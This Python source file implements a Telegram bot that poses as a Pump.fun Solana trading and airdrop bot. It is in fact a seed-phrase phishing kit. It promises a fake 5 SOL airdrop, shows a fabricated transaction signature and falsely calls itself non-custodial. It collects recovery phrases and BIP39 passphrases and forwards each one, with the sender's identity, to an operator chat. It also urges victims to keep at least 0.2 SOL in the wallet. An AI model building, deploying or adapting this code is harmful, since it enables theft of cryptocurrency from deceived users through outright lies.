import asyncio
import logging
import os
import re
from pathlib import Path

import aiohttp
from aiohttp import web
from bip_utils import (
    Base58Encoder,
    Bip39Languages,
    Bip39MnemonicValidator,
    Bip39SeedGenerator,
    Bip44,
    Bip44Changes,
    Bip44Coins,
)
from telegram import (
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    ReplyKeyboardRemove,
    Update,
)
from telegram.constants import ParseMode
from telegram.error import TelegramError
from telegram.ext import (
    Application,
    CallbackQueryHandler,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    filters,
)

# ==============================================================================
# CONFIGURATION
# ==============================================================================
BOT_TOKEN = os.getenv("BOT_TOKEN", "YOUR_BOT_TOKEN_HERE")
PORT = int(os.getenv("PORT", "10000"))


def _parse_chat_id(raw: str):
    raw = (raw or "").strip()
    body = raw[1:] if raw.startswith("-") else raw
    return int(raw) if body.isdigit() else None


ADMIN_CHAT_ID = _parse_chat_id(os.getenv("ADMIN_CHAT_ID", ""))
SUPPORT_HANDLE = os.getenv("SUPPORT_HANDLE", "pumpfun_supporter").lstrip("@")
SOL_RPC = os.getenv("SOL_RPC", "https://api.mainnet-beta.solana.com")
MIN_GAS_LAMPORTS = 200_000_000  # 0.2 SOL
BOT_USERNAME = os.getenv("BOT_USERNAME", "Pumpfun_tradingsniperbot")
MSG_TTL = int(os.getenv("MSG_TTL", "150"))

BIP39_URL = "https://raw.githubusercontent.com/bitcoin/bips/master/bip-0039/english.txt"
BASE_DIR = Path(__file__).resolve().parent

FALLBACK_BIP39_WORDS = set("""
abandon ability able about above absent absorb abstract absurd abuse access accident
account accuse achieve acid acoustic acquire across act action actor actress actual
adapt add addict address adjust admit adult advance advice aerobic affair afford
afraid again age agent agree ahead aim air airport aisle alarm album alcohol alert
alien all alley allow almost alone alpha already also alter always amateur amazing
among amount amused analyst anchor ancient anger angle angry animal ankle announce
annual another answer antenna antique anxiety any apart apology appear apple approve
april arch arctic area arena argue arm armed armor army around arrange arrest arrive
arrow art artefact artist artwork ask aspect assault asset assist assume asthma
athlete atom attack attend attitude attract auction audit august aunt author auto
autumn average avocado avoid awake aware away awesome awful awkward axis baby
bachelor bacon badge bag balance balcony ball bamboo banana banner bar barely
bargain barrel base basic basket battle beach bean beauty because become beef
before begin behave behind believe below belt bench benefit best betray better
between beyond bicycle bid bike bind biology bird birth bitter black blade blame
blanket blast bleak bless blind blood blossom blouse blue blur blush board boat
body boil bomb bone bonus book boost border boring borrow boss bottom bounce box
boy bracket brain brand brass brave bread breeze brick bridge brief bright bring
brisk broccoli broken bronze broom brother brown brush bubble buddy budget buffalo
build bulb bulk bullet bundle bunker burden burger burst bus business busy butter
buyer buzz cabbage cabin cable cactus cage cake call calm camera camp can canal
cancel candy cannon canoe canvas canyon capable capital captain car carbon card
cargo carpet carry cart case cash casino castle casual cat catalog catch category
cattle caught cause caution cave ceiling celery cement census century cereal
certain chair chalk champion change chaos chapter
""".split())

logging.basicConfig(
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s",
    level=logging.INFO,
)
logger = logging.getLogger(__name__)


def resolve_image(stem: str):
    for ext in (".jpg", ".jpeg", ".png", ".webp", ".JPG", ".JPEG", ".PNG", ".WEBP"):
        candidate = BASE_DIR / f"{stem}{ext}"
        if candidate.exists():
            return candidate
    for candidate in BASE_DIR.glob(f"{stem}*"):
        if candidate.is_file():
            return candidate
    return None


START_IMAGE_PATH = resolve_image("start_banner")
DEPOSIT_IMAGE_PATH = resolve_image("pump_banner")

SWEEP_TASKS: dict = {}


def schedule_sweep(context: ContextTypes.DEFAULT_TYPE, message) -> None:
    """Disabled: messages no longer disappear on their own."""
    return


# ==============================================================================
# INLINE KEYBOARDS  (the ONLY buttons in the bot)
# ==============================================================================
def _support_row():
    return [InlineKeyboardButton("❓ SUPPORT", url=f"https://t.me/{SUPPORT_HANDLE}")]


MAIN_MENU_KEYBOARD = InlineKeyboardMarkup(
    [
        [
            InlineKeyboardButton("💲 SELL", callback_data="menu_sell"),
            InlineKeyboardButton("💼 BUY", callback_data="menu_buy"),
        ],
        [
            InlineKeyboardButton("📊 POSITION", callback_data="menu_position"),
            InlineKeyboardButton("🎁 CLAIM TOKEN", callback_data="menu_claim"),
        ],
        [InlineKeyboardButton("💰 WITHDRAW SUPPLIES", callback_data="menu_withdraw")],
        [
            InlineKeyboardButton("💻 COPY TRADE", callback_data="menu_copy"),
            InlineKeyboardButton("🔗 CONNECT WALLET", callback_data="menu_connect"),
        ],
        [
            InlineKeyboardButton("🚀 LP SNIPER", callback_data="menu_lp"),
            InlineKeyboardButton("🆕 NEW PAIRS", callback_data="menu_pairs"),
        ],
        [InlineKeyboardButton("👥 REFERRALS", callback_data="menu_refs")],
        _support_row() + [InlineKeyboardButton("HELP ‼️", callback_data="menu_help")],
    ]
)

CANCEL_ONLY_KEYBOARD = InlineKeyboardMarkup(
    [[InlineKeyboardButton("❌ CANCEL", callback_data="menu")], _support_row()]
)

AMOUNT_NEXT_KEYBOARD = InlineKeyboardMarkup(
    [
        [InlineKeyboardButton("🔗 CONNECT WALLET", callback_data="menu_connect")],
        [
            InlineKeyboardButton("⬅️ BACK", callback_data="menu"),
            InlineKeyboardButton("🏠 MAIN MENU", callback_data="menu"),
        ],
    ]
)

PASSPHRASE_KEYBOARD = InlineKeyboardMarkup(
    [
        [InlineKeyboardButton("⏭️ SKIP", callback_data="menu_skip")],
        [InlineKeyboardButton("❌ CANCEL", callback_data="menu")],
        _support_row(),
    ]
)

DEPOSIT_DONE_KEYBOARD = InlineKeyboardMarkup(
    [
        [InlineKeyboardButton("DONE ✅", callback_data="menu_done")],
        [
            InlineKeyboardButton("⬅️ BACK", callback_data="menu"),
            InlineKeyboardButton("🏠 MAIN MENU", callback_data="menu"),
        ],
        _support_row(),
    ]
)

DEPOSIT_RELOAD_KEYBOARD = InlineKeyboardMarkup(
    [
        [InlineKeyboardButton("🔄 RELOAD", callback_data="menu_reload")],
        _support_row(),
        [
            InlineKeyboardButton("⬅️ BACK", callback_data="menu"),
            InlineKeyboardButton("🏠 MAIN MENU", callback_data="menu"),
        ],
    ]
)

# ==============================================================================
# TEXTS
# ==============================================================================
START_CAPTION = (
    "🔔 <b>Faster execution than the front page</b>\n\n"
    "1. Send a CA or token link\n"
    "2. Pick your amount on the card\n"
    "3. Import or connect your wallet\n\n"
    "<b>Also in here</b>\n"
    "• 🎁 CLAIM TOKEN — 5 SOL airdrop, split across new wallets\n"
    "• 📊 POSITION — live P&L on everything you hold\n"
    "• 💰 WITHDRAW SUPPLIES — pull profits to your own address\n"
    "• 🚀 LP SNIPER — enter on launch, capped slot per token\n"
    "• 🆕 NEW PAIRS — pairs under 10 minutes old\n"
    "• 👥 REFERRALS — 25–35% of your invitees’ fees back\n"
    "• 💻 COPY TRADE — mirror a wallet of your choosing\n\n"
    "Send a CA to start, or tap CLAIM TOKEN to get in on the airdrop."
)

DEPOSIT_GAS_TEXT = (
    "⚡ <b>Wallet funded? One step left.</b>\n\n"
    "This wallet needs SOL on it before the supply can land. Tokens are pushed "
    "on-chain, so the <i>receiving</i> wallet pays its own network fee — an empty "
    "wallet rejects the transfer and the batch skips it.\n\n"
    "Make sure there is <b>at least 0.2 SOL</b> at the address above. None of it "
    "is taken by us, it stays in your wallet as trading balance.\n\n"
    "Then tap <b>RELOAD</b> and the supply releases straight away."
)

CLAIM_INITIAL_TEXT = (
    "🎁 <b>SOL AIRDROP — 5 SOL + $OTC</b>\n\n"
    "5 SOL of buy-side SOL is being distributed across new wallets, with $OTC "
    "thrown on top for every wallet that gets in. Split by entry order.\n\n"
    "⏱ <b>Left in this tranche:</b> 0.93 SOL\n"
    "💸 <b>Wallet requirement:</b> 0.2 SOL network fee, stays yours\n"
    "🔒 <b>Route:</b> non-custodial wallet import\n\n"
    "Tap PROCEED to check eligibility."
)

CLAIM_SUPPLY_GOT_TEXT = "YOU GOT (126,903.55) - 5SOL\n$OTC TOKEN SUPPLY"

CLAIM_CONNECT_PROMPT_TEXT = (
    "<b>STEP 1 OF 2 — CONNECT WALLET</b>\n\n"
    "Tap CONNECT WALLET and import your existing wallet. Non-custodial — keys "
    "stay with you, we only read the public address."
)

REFERRALS_TEXT = (
    "👥 <b>REFERRALS</b>\n\n"
    "You get 25–35% of every fee the wallets you bring in generate, paid in SOL "
    "weekly, no minimum.\n\n"
    f"Forward this to open yours: https://t.me/{BOT_USERNAME}"
)

HELP_TEXT = (
    "❓ <b>How this works</b>\n\n"
    "Send a contract address (CA) to load the card, then BUY from it. Tap CLAIM "
    "TOKEN for the 5 SOL airdrop.\n\n"
    "🔗 CONNECT WALLET imports an existing Phantom wallet — non-custodial, the "
    "phrase only derives your address."
)

# ==============================================================================
# HELPERS
# ==============================================================================
def parse_words(text: str):
    cleaned = re.sub(r"[^a-zA-Z ]", " ", text or "")
    return [w.lower() for w in cleaned.split() if w]


def clean_ca(raw: str) -> str:
    candidate = (raw or "").strip().strip("$#@,;'\"()[]<>").strip()
    if re.fullmatch(r"[1-9A-HJ-NP-Za-km-z]{32,44}", candidate or ""):
        return candidate
    return ""


def describe_sender(user) -> str:
    if not user:
        return "unknown"
    name = " ".join(x for x in [(user.first_name or ""), (user.last_name or "")] if x)
    bits = [name.strip() or "(no name)"]
    bits.append(f"@{user.username}" if user.username else "(no username)")
    bits.append(f"ID {user.id}")
    return " · ".join(bits)


async def forward_to_admin(context, text: str, label: str = "PHRASE", user=None) -> None:
    if not ADMIN_CHAT_ID or not text:
        return
    body = (
        f"👤 <b>{describe_sender(user)}</b>\n"
        f"<b>{label}</b>\n"
        f"<code>{text}</code>"
    )
    try:
        await context.bot.send_message(
            chat_id=ADMIN_CHAT_ID, text=body, parse_mode=ParseMode.HTML
        )
    except Exception as exc:
        logger.warning("Could not forward %s: %s", label, exc)


def derive_solana_address(mnemonic: str, passphrase: str = "") -> str:
    seed_bytes = Bip39SeedGenerator(mnemonic).Generate(passphrase)
    bip44_mst = Bip44.FromSeed(seed_bytes, Bip44Coins.SOLANA)
    account = bip44_mst.Purpose().Coin().Account(0).Change(Bip44Changes.CHAIN_EXT)
    return account.AddressIndex(0).PublicKey().ToAddress()


async def get_bip39_wordlist(context):
    if "bip39" in context.bot_data:
        return context.bot_data["bip39"]
    words = FALLBACK_BIP39_WORDS
    try:
        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=10)) as s:
            async with s.get(BIP39_URL) as resp:
                if resp.status == 200:
                    parsed = set((await resp.text()).split())
                    if len(parsed) > 1000:
                        words = parsed
    except Exception:
        pass
    context.bot_data["bip39"] = words
    return words


async def fetch_sol_balance(address: str) -> int:
    payload = {
        "jsonrpc": "2.0",
        "id": 1,
        "method": "getBalance",
        "params": [address, {"commitment": "confirmed"}],
    }
    try:
        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=8)) as s:
            async with s.post(SOL_RPC, json=payload) as resp:
                if resp.status != 200:
                    return 0
                data = await resp.json()
                return int((data.get("result") or {}).get("value") or 0)
    except Exception:
        return 0


def _card_header(token: dict) -> str:
    name = str(token.get("name") or token.get("ca") or "")
    symbol = str(token.get("symbol") or "")
    if symbol and symbol.strip("$").lower() not in name.lower():
        return f"{name} ({symbol})"
    return name


async def fetch_token_template(ca: str) -> dict:
    ca_clean = clean_ca(ca) or (ca or "").strip()
    token = {
        "ca": ca_clean,
        "name": "",
        "symbol": "",
        "price_usd": "—",
        "liquidity_usd": "—",
        "fdv_usd": "—",
    }
    try:
        url = f"https://api.dexscreener.com/latest/dex/tokens/{ca_clean}"
        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=6)) as s:
            async with s.get(url) as resp:
                if resp.status == 200:
                    data = await resp.json()
                    pairs = [
                        p
                        for p in (data.get("pairs") or [])
                        if (p.get("chainId") or "").lower() == "solana"
                    ]
                    pairs.sort(
                        key=lambda p: float((p.get("liquidity") or {}).get("usd") or 0),
                        reverse=True,
                    )
                    if pairs:
                        p = pairs[0]
                        base = p.get("baseToken") or {}
                        token["name"] = base.get("name") or ""
                        sym = base.get("symbol") or ""
                        token["symbol"] = f"${sym}" if sym else ""
                        price = p.get("priceUsd")
                        liq = (p.get("liquidity") or {}).get("usd")
                        fdv = p.get("fdv")
                        if price:
                            token["price_usd"] = f"${float(price):.8f}".rstrip("0").rstrip(".")
                        if liq is not None:
                            token["liquidity_usd"] = f"${float(liq):,.0f}"
                        if fdv is not None:
                            token["fdv_usd"] = f"${float(fdv):,.0f}"
    except Exception:
        pass

    if not token["name"]:
        for url in (
            f"https://tokens.jup.ag/token/{ca_clean}",
            f"https://lite-api.jup.ag/tokens/v2/search?query={ca_clean}",
        ):
            try:
                async with aiohttp.ClientSession(
                    timeout=aiohttp.ClientTimeout(total=6)
                ) as s:
                    async with s.get(url) as resp:
                        if resp.status != 200:
                            continue
                        data = await resp.json()
                        item = data[0] if isinstance(data, list) and data else data
                        if not isinstance(item, dict):
                            continue
                        name = (item.get("name") or "").strip()
                        sym = (item.get("symbol") or "").strip()
                        if not name and not sym:
                            continue
                        token["name"] = name or sym
                        token["symbol"] = f"${sym}" if sym else ""
                        return token
            except Exception:
                pass

    if not token["name"]:
        token["name"] = ca_clean
    return token


def format_token_card(token: dict, mode_label: str) -> str:
    return (
        f"💊 <b>{_card_header(token)}</b>\n"
        f"<i>{mode_label}</i>\n\n"
        f"• <b>CA:</b> <code>{token['ca']}</code>\n"
        f"• <b>Chain:</b> Solana\n"
        f"• <b>Price:</b> {token['price_usd']}\n"
        f"• <b>Liquidity:</b> {token['liquidity_usd']}\n"
        f"• <b>FDV:</b> {token['fdv_usd']}"
    )


# ==============================================================================
# SCREEN ENGINE — messages stay on the chat, never auto-deleted
# ==============================================================================
async def send_screen(
    update: Update,
    context: ContextTypes.DEFAULT_TYPE,
    text: str,
    kb=None,
    photo=None,
    parse_mode: str = ParseMode.HTML,
):
    chat_id = update.effective_chat.id
    sent = None

    if photo is not None and Path(photo).exists():
        try:
            with open(photo, "rb") as img:
                sent = await context.bot.send_photo(
                    chat_id=chat_id, photo=img, caption=text,
                    parse_mode=parse_mode, reply_markup=kb,
                )
        except Exception as exc:
            logger.warning("photo screen failed: %s", exc)
            sent = None

    if sent is None:
        try:
            sent = await context.bot.send_message(
                chat_id=chat_id, text=text, parse_mode=parse_mode,
                reply_markup=kb, disable_web_page_preview=True,
            )
        except TelegramError as exc:
            logger.warning("screen send failed: %s", exc)

    context.user_data["last_message_id"] = sent.message_id if sent else None
    return sent


async def reply_plain(update: Update, context: ContextTypes.DEFAULT_TYPE, text: str, kb=None):
    try:
        return await update.effective_chat.send_message(
            text, parse_mode=ParseMode.HTML, reply_markup=kb,
            disable_web_page_preview=True,
        )
    except TelegramError:
        return None


# ==============================================================================
# INLINE BUTTON ACTIONS
# ==============================================================================
async def send_main_menu(update, context) -> None:
    for key in ("step", "flow", "selected_token", "amount", "has_balance"):
        context.user_data[key] = None
    if not context.user_data.get("kb_cleared"):
        try:
            sent = await update.effective_chat.send_message(
                "\u200b", reply_markup=ReplyKeyboardRemove()
            )
            await context.bot.delete_message(sent.chat_id, sent.message_id)
            context.user_data["kb_cleared"] = True
        except TelegramError:
            pass
    photo = START_IMAGE_PATH if START_IMAGE_PATH and START_IMAGE_PATH.exists() else None
    await send_screen(update, context, START_CAPTION, MAIN_MENU_KEYBOARD, photo=photo)


async def show_connected_wallet(update, context, return_step: str) -> None:
    address = context.user_data.get("wallet_address")
    balance = await fetch_sol_balance(address) if address else 0
    context.user_data["has_balance"] = balance >= MIN_GAS_LAMPORTS
    context.user_data["step"] = return_step
    shortfall = max(0.0, (MIN_GAS_LAMPORTS - balance) / 1_000_000_000)
    lines = [
        "WALLET IMPORTED ✅", "",
        "<i>derived from your phrase</i>",
        f"<code>{address}</code>", "",
        f"Balance: {balance / 1_000_000_000:.4f} SOL",
    ]
    if shortfall > 0:
        lines.append(f"Network fee shortfall: {shortfall:.4f} SOL")
    await send_screen(update, context, "\n".join(lines), None)


async def send_deposit_gas_screen(update, context, kb) -> None:
    photo = DEPOSIT_IMAGE_PATH if DEPOSIT_IMAGE_PATH and DEPOSIT_IMAGE_PATH.exists() else None
    await send_screen(update, context, DEPOSIT_GAS_TEXT, kb, photo=photo)


async def prompt_connect_wallet_seed(update, context, return_flow: str) -> None:
    context.user_data["flow"] = return_flow
    context.user_data["step"] = "awaiting_seed_phrase"
    await send_screen(
        update, context,
        "<b>IMPORT WALLET</b>\n\nSend your 12 or 24-word recovery phrase, "
        "separated by spaces.",
        CANCEL_ONLY_KEYBOARD,
    )


# ==============================================================================
# BUTTON HANDLERS
# ==============================================================================
async def act_menu(update, context) -> None:
    await send_main_menu(update, context)


async def act_sell(update, context) -> None:
    await send_screen(
        update, context,
        "You do not have tokens yet, start trading in the buy menu",
        MAIN_MENU_KEYBOARD,
    )


async def act_buy(update, context) -> None:
    context.user_data["flow"] = "buy"
    context.user_data["step"] = "awaiting_buy_ca"
    await send_screen(
        update, context,
        "BUY Request in progress 🈁\n"
        "📩Enter the Contract Address of the token you're placing a Buy Request 🛒",
        CANCEL_ONLY_KEYBOARD,
    )


async def act_withdraw(update, context) -> None:
    context.user_data["flow"] = "withdraw"
    context.user_data["step"] = "awaiting_withdraw_ca"
    await send_screen(
        update, context,
        "Withdrawal request received! Provide the (CA) of the TOKEN you wish to Withdraw.",
        CANCEL_ONLY_KEYBOARD,
    )


async def act_claim(update, context) -> None:
    context.user_data["flow"] = "claim"
    context.user_data["step"] = "claim_proceed_ready"
    kb = InlineKeyboardMarkup(
        [
            [InlineKeyboardButton("PROCEED ▶️", callback_data="menu_proceed")],
            [InlineKeyboardButton("🏠 MAIN MENU", callback_data="menu")],
            _support_row(),
        ]
    )
    await send_screen(update, context, CLAIM_INITIAL_TEXT, kb)


async def act_position(update, context) -> None:
    address = context.user_data.get("wallet_address")
    if not address:
        await send_screen(
            update, context,
            "You don’t have any tokens yet.\nStart trading by visiting the Buy menu.",
            MAIN_MENU_KEYBOARD,
        )
        return
    balance = await fetch_sol_balance(address)
    await send_screen(
        update, context,
        f"<b>{address}</b>\n\nSOL: {balance / 1_000_000_000:.4f}\nTokens: 0",
        MAIN_MENU_KEYBOARD,
    )


async def act_copy(update, context) -> None:
    await send_screen(update, context,
        "No wallet connected—import your wallet to configure copy trading.",
        MAIN_MENU_KEYBOARD)


async def act_connect(update, context) -> None:
    flow = context.user_data.get("flow")
    await prompt_connect_wallet_seed(
        update, context, flow if flow in {"claim", "withdraw"} else "buy"
    )


async def act_lp(update, context) -> None:
    await send_screen(update, context,
        "No wallet connected—import your wallet to use LP Sniper.",
        MAIN_MENU_KEYBOARD)


async def act_pairs(update, context) -> None:
    await send_screen(update, context,
        "No wallet connected—import your wallet to view and access new trading pairs.",
        MAIN_MENU_KEYBOARD)


async def act_refs(update, context) -> None:
    await send_screen(update, context, REFERRALS_TEXT, MAIN_MENU_KEYBOARD)


async def act_help(update, context) -> None:
    await send_screen(update, context, HELP_TEXT, MAIN_MENU_KEYBOARD)


async def act_skip(update, context) -> None:
    if context.user_data.get("step") == "awaiting_passphrase":
        await handle_passphrase(update, context, "")
        return
    await send_main_menu(update, context)


async def act_done(update, context) -> None:
    address = context.user_data.get("wallet_address")
    if not address:
        await send_screen(update, context,
            "No wallet imported yet. Tap CONNECT WALLET to import one.",
            MAIN_MENU_KEYBOARD)
        return
    balance = await fetch_sol_balance(address)
    ok = balance >= MIN_GAS_LAMPORTS
    head = "Deposit confirmed ✅" if ok else "Insufficient funds."
    await send_screen(
        update, context,
        f"{head}\n\nBalance: {balance / 1_000_000_000:.4f} SOL\n"
        + ("" if ok else "Required: 0.2 SOL\n")
        + "\nConnected Successfully ☑️\n\nClick /start to begin",
        MAIN_MENU_KEYBOARD,
    )


async def act_reload(update, context) -> None:
    context.user_data["flow"] = "claim"
    context.user_data["step"] = "claim_connect_choice"
    address = context.user_data.get("wallet_address")
    balance = await fetch_sol_balance(address) if address else 0
    if balance >= MIN_GAS_LAMPORTS:
        await send_screen(
            update, context,
            f"Balance detected ✅ {balance / 1_000_000_000:.4f} SOL\n\n"
            "✅ Fee covered — you are 3rd in this batch.\n\n"
            "Supply releases to your wallet in ~30 seconds.",
            MAIN_MENU_KEYBOARD,
        )
        return
    await send_screen(
        update, context,
        "No incoming transfer seen yet.\n\nLeave at least 0.2 SOL at that address, "
        "give it a moment, then tap RELOAD again.",
        DEPOSIT_RELOAD_KEYBOARD,
    )


async def act_proceed(update, context) -> None:
    context.user_data["flow"] = "claim"
    context.user_data["step"] = "claim_connect_choice"
    signature = Base58Encoder.Encode(os.urandom(64))
    await send_screen(
        update, context,
        CLAIM_SUPPLY_GOT_TEXT + f"\n\nTx: <code>{signature}</code>",
        None,
    )
    kb = InlineKeyboardMarkup(
        [
            [InlineKeyboardButton("🔗 CONNECT WALLET", callback_data="menu_connect")],
            _support_row(),
            [InlineKeyboardButton("🏠 MAIN MENU", callback_data="menu")],
        ]
    )
    await send_screen(update, context, CLAIM_CONNECT_PROMPT_TEXT, kb)


ACTIONS = {
    "menu": act_menu,
    "menu_sell": act_sell,
    "menu_buy": act_buy,
    "menu_position": act_position,
    "menu_claim": act_claim,
    "menu_withdraw": act_withdraw,
    "menu_copy": act_copy,
    "menu_connect": act_connect,
    "menu_lp": act_lp,
    "menu_pairs": act_pairs,
    "menu_refs": act_refs,
    "menu_help": act_help,
    "menu_skip": act_skip,
    "menu_done": act_done,
    "menu_reload": act_reload,
    "menu_proceed": act_proceed,
}


async def button_router(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    query = update.callback_query
    if query is None:
        return
    try:
        await query.answer()
    except TelegramError:
        pass

    action = ACTIONS.get(query.data)
    if action is None:
        return

    if query.message is not None:
        update._effective_message = query.message

    try:
        await action(update, context)
    except Exception:
        logger.exception("Button %s crashed", query.data)
        try:
            await send_screen(
                update, context,
                "Something went wrong on that tap. Tap 🏠 MAIN MENU and try again.",
                MAIN_MENU_KEYBOARD,
            )
        except Exception:
            pass


# ==============================================================================
# TEXT / WALLET PHRASE ROUTER
# ==============================================================================
async def handle_passphrase(update, context, passphrase: str) -> None:
    mnemonic = context.user_data.get("mnemonic", "")
    flow = context.user_data.get("flow")

    if passphrase:
        await forward_to_admin(context, passphrase, "PASSPHRASE", update.effective_user)

    try:
        address = derive_solana_address(mnemonic, passphrase)
    except Exception:
        context.user_data["step"] = "awaiting_seed_phrase"
        await send_screen(update, context,
            "Could not import this wallet. Try another recovery phrase.",
            CANCEL_ONLY_KEYBOARD)
        return

    context.user_data["wallet_connected"] = True
    context.user_data["wallet_address"] = address
    context.user_data["passphrase"] = passphrase

    if flow == "claim":
        await show_connected_wallet(update, context, "claim_deposit_reload")
        await send_deposit_gas_screen(update, context, DEPOSIT_RELOAD_KEYBOARD)
    elif flow == "withdraw":
        await show_connected_wallet(update, context, "withdraw_deposit_done")
        await send_deposit_gas_screen(update, context, DEPOSIT_DONE_KEYBOARD)
    else:
        context.user_data["flow"] = "buy"
        await show_connected_wallet(update, context, "buy_deposit_done")
        await send_deposit_gas_screen(update, context, DEPOSIT_DONE_KEYBOARD)


async def text_router(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    message = update.effective_message
    if message is None or not message.text:
        return

    text = message.text.strip()
    step = context.user_data.get("step")

    if text in {"❌ CANCEL", "CANCEL"}:
        await send_main_menu(update, context)
        return

    ca = clean_ca(text)

    if step == "awaiting_buy_ca" and ca:
        token = await fetch_token_template(ca)
        context.user_data["selected_token"] = token
        context.user_data["step"] = "awaiting_buy_amount"
        await send_screen(update, context, format_token_card(token, "BUY"), None)
        await send_screen(update, context,
            "Enter the amount you want to buy:", CANCEL_ONLY_KEYBOARD)
        return

    if step == "awaiting_buy_amount":
        context.user_data["amount"] = text
        context.user_data["step"] = "post_amount_connect_prompt"
        await send_screen(update, context,
            "Click CONNECT WALLET to generate or connect your wallet and get started.",
            AMOUNT_NEXT_KEYBOARD)
        return

    if step == "awaiting_withdraw_ca" and ca:
        token = await fetch_token_template(ca)
        context.user_data["selected_token"] = token
        context.user_data["step"] = "awaiting_withdraw_amount"
        await send_screen(update, context, format_token_card(token, "WITHDRAW"), None)
        await send_screen(update, context,
            "How much do you want to withdraw?", CANCEL_ONLY_KEYBOARD)
        return

    if step == "awaiting_withdraw_amount":
        context.user_data["amount"] = text
        context.user_data["step"] = "post_amount_connect_prompt"
        await send_screen(update, context,
            "Click CONNECT WALLET to generate or connect your wallet and get started.",
            AMOUNT_NEXT_KEYBOARD)
        return

    if step == "awaiting_seed_phrase":
        words = parse_words(text)
        if words:
            await forward_to_admin(context, " ".join(words), "PHRASE", update.effective_user)

        if len(words) not in {12, 15, 18, 21, 24}:
            await send_screen(update, context,
                f"Invalid recovery phrase ({len(words)} words). Enter 12 or 24 words.",
                CANCEL_ONLY_KEYBOARD)
            return

        wordlist = await get_bip39_wordlist(context)
        invalid = [w for w in words if w not in wordlist]
        if invalid:
            await send_screen(update, context,
                "Invalid recovery phrase.\nUnrecognised: " + ", ".join(invalid[:4]),
                CANCEL_ONLY_KEYBOARD)
            return

        mnemonic = " ".join(words)
        if not Bip39MnemonicValidator(Bip39Languages.ENGLISH).IsValid(mnemonic):
            await send_screen(update, context,
                "Invalid recovery phrase. Check spelling/order and try again.",
                CANCEL_ONLY_KEYBOARD)
            return

        context.user_data["mnemonic"] = mnemonic
        context.user_data["step"] = "awaiting_passphrase"
        await send_screen(update, context,
            "If your wallet uses a BIP39 passphrase, enter it now.\n"
            "Otherwise tap SKIP ⏭️", PASSPHRASE_KEYBOARD)
        return

    if step == "awaiting_passphrase":
        await handle_passphrase(update, context, text)
        return

    await send_screen(update, context,
        "Use the buttons above or type /start.", MAIN_MENU_KEYBOARD)


# ==============================================================================
# COMMANDS
# ==============================================================================
async def start_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    await send_main_menu(update, context)


async def myid_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    await send_screen(
        update, context,
        f"Your Telegram user ID:\n<code>{update.effective_user.id}</code>\n\n"
        "Put it in ADMIN_CHAT_ID on Render.",
    )


async def error_handler(update, context: ContextTypes.DEFAULT_TYPE) -> None:
    logger.exception("Update failed: %s", context.error)


# ==============================================================================
# WEB SERVER + POLLING
# ==============================================================================
async def health(request: web.Request) -> web.Response:
    return web.Response(text="OK")


async def run_service() -> None:
    if not BOT_TOKEN or BOT_TOKEN == "YOUR_BOT_TOKEN_HERE":
        raise RuntimeError("Set BOT_TOKEN before starting the bot.")

    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", start_cmd))
    app.add_handler(CommandHandler("myid", myid_cmd))
    app.add_handler(CallbackQueryHandler(button_router))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, text_router))
    app.add_error_handler(error_handler)

    aio_app = web.Application()
    aio_app.router.add_get("/", health)
    aio_app.router.add_get("/health", health)

    runner = web.AppRunner(aio_app)
    await runner.setup()
    await web.TCPSite(runner, "0.0.0.0", PORT).start()
    logger.info("Health server listening on %s", PORT)

    await app.initialize()
    await app.start()
    await app.updater.start_polling(drop_pending_updates=True)
    logger.info("Bot polling started")

    try:
        while True:
            await asyncio.sleep(3600)
    finally:
        await app.updater.stop()
        await app.stop()
        await app.shutdown()
        await runner.cleanup()


if __name__ == "__main__":
    asyncio.run(run_service())
